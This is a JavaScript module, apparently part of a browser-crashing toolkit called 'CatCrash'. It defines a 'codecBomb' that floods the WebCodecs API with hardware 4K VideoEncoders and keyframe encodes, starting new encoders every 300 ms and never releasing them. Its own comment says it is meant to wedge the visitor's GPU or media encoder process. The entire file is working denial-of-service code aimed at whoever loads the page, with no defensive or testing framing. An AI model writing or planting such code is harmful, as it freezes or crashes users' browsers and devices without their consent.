(function () {
    'use strict';

    const CC = window.CatCrash = window.CatCrash || {};

    // hardware video encoder flood, tries to wedge the gpu/media encoder proces
    function codecBomb() {
        CC.try(function () {
            if (!window.VideoEncoder || !window.VideoFrame) return;

            const canvas = document.createElement('canvas');
            canvas.width = 3840;
            canvas.height = 2160;
            canvas.getContext('2d');
            CC._codecCanvas = canvas;

            const make = function () {
                CC.try(function () {
                    const enc = new VideoEncoder({
                        output: function () { CC._codecOut = (CC._codecOut || 0) + 1; },
                        error: function () {}
                    });
                    enc.configure({
                        codec: 'avc1.640033',
                        width: 3840,
                        height: 2160,
                        bitrate: 20000000,
                        framerate: 120,
                        hardwareAcceleration: 'prefer-hardware',
                        latencyMode: 'realtime'
                    });
                    CC._encoders = CC._encoders || [];
                    CC._encoders.push(enc);

                    const frame = new VideoFrame(canvas, { timestamp: performance.now() * 1000 });
                    for (let i = 0; i < 16; i++) {
                        CC.try(function () { enc.encode(frame, { keyFrame: true }); });
                    }
                    CC.later(0, function () { CC.try(function () { frame.close(); }); });
                });
            };

            for (let i = 0; i < 8; i++) make();
            CC.every(300, function () {
                for (let i = 0; i < 3; i++) make();
            });
        });
    }

    CC.mediaBomb = function () {
        CC.try(codecBomb);
    };
})();
